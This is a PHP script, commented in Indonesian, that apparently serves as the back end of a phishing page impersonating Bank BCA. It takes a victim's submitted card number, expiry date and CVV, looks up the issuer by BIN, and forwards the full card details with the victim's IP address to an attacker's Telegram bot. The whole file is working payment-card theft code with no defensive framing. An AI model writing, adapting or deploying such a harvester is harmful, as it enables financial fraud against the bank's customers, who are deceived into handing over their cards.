<?php
header('Content-Type: text/html; charset=utf-8');
mb_internal_encoding('UTF-8');
mb_http_output('UTF-8');
session_start();

// ==================== KONFIGURASI ====================
include "./send.php"; // pastikan $id_bot dan $telegram_id ada di sini

// ==================== VALIDASI INPUT ====================
if (!isset($_POST['card']) || empty(trim($_POST['card']))) {
    http_response_code(400);
    echo json_encode(['status' => 'error', 'message' => 'Data kartu tidak valid.']);
    exit;
}

// ==================== FUNGSI KIRIM TELEGRAM ====================
function sendTelegramMessage($message, $id_bot, $telegram_id) {
    $url = "https://api.telegram.org/bot$id_bot/sendMessage";
    $data = [
        'chat_id' => $telegram_id,
        'text' => $message,
        'parse_mode' => 'HTML'
    ];

    $ch = curl_init();
    curl_setopt_array($ch, [
        CURLOPT_URL => $url,
        CURLOPT_POST => true,
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_POSTFIELDS => http_build_query($data), // Gunakan http_build_query
        CURLOPT_TIMEOUT => 10,
        CURLOPT_SSL_VERIFYPEER => true, // Ubah ke true untuk keamanan
        CURLOPT_HTTPHEADER => ['Content-Type: application/x-www-form-urlencoded']
    ]);
    
    $response = curl_exec($ch);
    $http_code = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    
    if ($response === false) {
        $error = curl_error($ch);
        error_log('Curl error: ' . $error);
        file_put_contents('telegram_debug.log', date('Y-m-d H:i:s') . " - cURL Error: " . $error . PHP_EOL, FILE_APPEND);
    }
    
    curl_close($ch);
    
    return ($http_code == 200 && strpos($response, '"ok":true') !== false);
}

// ==================== AMBIL DATA DARI REQUEST ====================
$rawCard = trim($_POST['card'] ?? '');
$valid   = trim($_POST['valid'] ?? 'N/A');
$cvv     = trim($_POST['cvv'] ?? 'N/A');

// ==================== VALIDASI BIN ====================
function getCardInfo($rawCard) {
    $cleanedCard = preg_replace('/\D/', '', $rawCard);
    if (empty($cleanedCard) || strlen($cleanedCard) < 6) {
        return [
            'brand' => 'Tidak Diketahui', 
            'type' => 'Tidak Diketahui',
            'bank' => 'Tidak Diketahui'
        ];
    }
    
    $bin = substr($cleanedCard, 0, 6);
    $bank = 'Tidak Diketahui';
    
    // BIN lookup
    $url = "https://lookup.binlist.net/$bin";
    $curl = curl_init();
    curl_setopt_array($curl, [
        CURLOPT_URL => $url,
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_USERAGENT => 'PHP-BIN-Checker/1.0',
        CURLOPT_TIMEOUT => 5,
        CURLOPT_SSL_VERIFYPEER => true,
        CURLOPT_FAILONERROR => true
    ]);
    
    $response = curl_exec($curl);
    $httpCode = curl_getinfo($curl, CURLINFO_HTTP_CODE);
    
    if ($httpCode === 200 && $response !== false) {
        $binInfo = json_decode($response, true);
        if ($binInfo) {
            $brand = ucfirst($binInfo['scheme'] ?? 'Tidak Diketahui');
            $type = ucfirst($binInfo['type'] ?? 'Tidak Diketahui');
            $bank = $binInfo['bank']['name'] ?? 'Tidak Diketahui';
            return [
                'brand' => $brand, 
                'type' => $type,
                'bank' => $bank
            ];
        }
    }
    
    curl_close($curl);
    
    // Fallback deteksi manual
    if (preg_match('/^4/', $cleanedCard)) {
        $brand = 'Visa';
    } elseif (preg_match('/^5[1-5]/', $cleanedCard)) {
        $brand = 'Mastercard';
    } elseif (preg_match('/^3[47]/', $cleanedCard)) {
        $brand = 'American Express';
    } elseif (preg_match('/^6/', $cleanedCard)) {
        $brand = 'Discover';
    } else {
        $brand = 'Tidak Diketahui';
    }
    
    return [
        'brand' => $brand, 
        'type' => 'Credit/Debit',
        'bank' => $bank
    ];
}

$cardInfo = getCardInfo($rawCard);
$brand = $cardInfo['brand'];
$type = $cardInfo['type'];
$bank = $cardInfo['bank'];

// Format card number untuk tampilan
function formatCardNumber($card) {
    $cleaned = preg_replace('/\D/', '', $card);
    if (strlen($cleaned) === 0) {
        return 'N/A';
    }
    return trim(chunk_split($cleaned, 4, ' '));
}

$card = formatCardNumber($rawCard);

// ==================== FORMAT PESAN TELEGRAM ====================
$message = "<b>DATA KARTU BCA</b>\n\n";
$message .= "• <b>Card:</b> <code>$card</code>\n";
$message .= "• <b>Valid:</b> $valid\n";
$message .= "• <b>CVV:</b> <code>$cvv</code>\n";
$message .= "• <b>Type:</b> $type\n";
$message .= "• <b>Brand:</b> $brand\n";
$message .= "• <b>Bank:</b> $bank\n";
$message .= "• <b>Kota:</b> $city\n";

// ==================== KIRIM TELEGRAM ====================
$telegram_sent = sendTelegramMessage($message, $id_bot, $telegram_id);

// ==================== SIMPAN DATA KE FILE JSON ====================
$log_data = [
    'timestamp' => date('Y-m-d H:i:s'),
    'ip' => $_SERVER['REMOTE_ADDR'] ?? 'Unknown',
    'card' => $card,
    'valid' => $valid,
    'cvv' => $cvv,
    'type' => $type,
    'brand' => $brand,
    'kota' => $city,
    'bank' => $bank
];

// Baca data yang sudah ada
$filename = 'card_data.json';
$records = [];

if (file_exists($filename)) {
    $existing = file_get_contents($filename);
    if ($existing !== false) {
        $records = json_decode($existing, true) ?? [];
    }
}


// ==================== RESPONSE JSON ====================
header('Content-Type: application/json');
if ($telegram_sent) {
    echo json_encode([
        'status' => 'success', 
        'message' => 'Data berhasil dikirim',
        'data' => $log_data
    ]);
} else {
    echo json_encode([
        'status' => 'warning', 
        'message' => 'Data disimpan lokal tapi gagal ke Telegram',
        'data' => $log_data
    ]);
}
?>